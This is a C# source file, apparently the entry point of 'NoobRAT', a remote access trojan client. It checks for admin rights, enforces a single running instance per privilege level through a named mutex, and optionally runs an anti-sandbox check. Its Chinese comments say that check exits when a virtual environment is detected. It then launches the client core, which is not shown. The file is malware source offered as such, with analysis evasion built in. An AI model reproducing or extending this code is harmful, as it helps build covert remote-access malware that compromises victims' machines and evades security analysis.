using System;
using System.Runtime.InteropServices;
using System.Threading;
using NoobRAT.Net;

namespace NoobRAT
{
    internal static class Program
    {
        private const string MutexName = "NoobRAT_Client_Mutex_9F3A";

        [DllImport("shell32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool IsUserAnAdmin();

        [STAThread]
        private static void Main()
        {
#if ANTISANDBOX
            // 反沙箱检测：虚拟环境评分超限则等待 3 秒退出；未定义符号时整段剔除
            AntiSandbox.Check();
#endif
            // 提权与普通实例使用不同互斥锁：管理员实例不被普通实例的锁挡住
            bool admin = false;
            try { admin = IsUserAnAdmin(); } catch { }
            string name = MutexName + (admin ? "-admin" : "");

            // 单实例互斥锁：同权限级别下已存在一个运行实例时，新进程直接退出，保留旧实例
            bool createdNew;
            var mutex = new Mutex(false, name, out createdNew);
            if (!createdNew)
            {
                mutex.Dispose();
                return;
            }

            try
            {
                try { mutex.WaitOne(); } catch (AbandonedMutexException) { }
                new ClientCore().Run();
            }
            finally
            {
                mutex.ReleaseMutex();
                mutex.Dispose();
            }
        }
    }
}
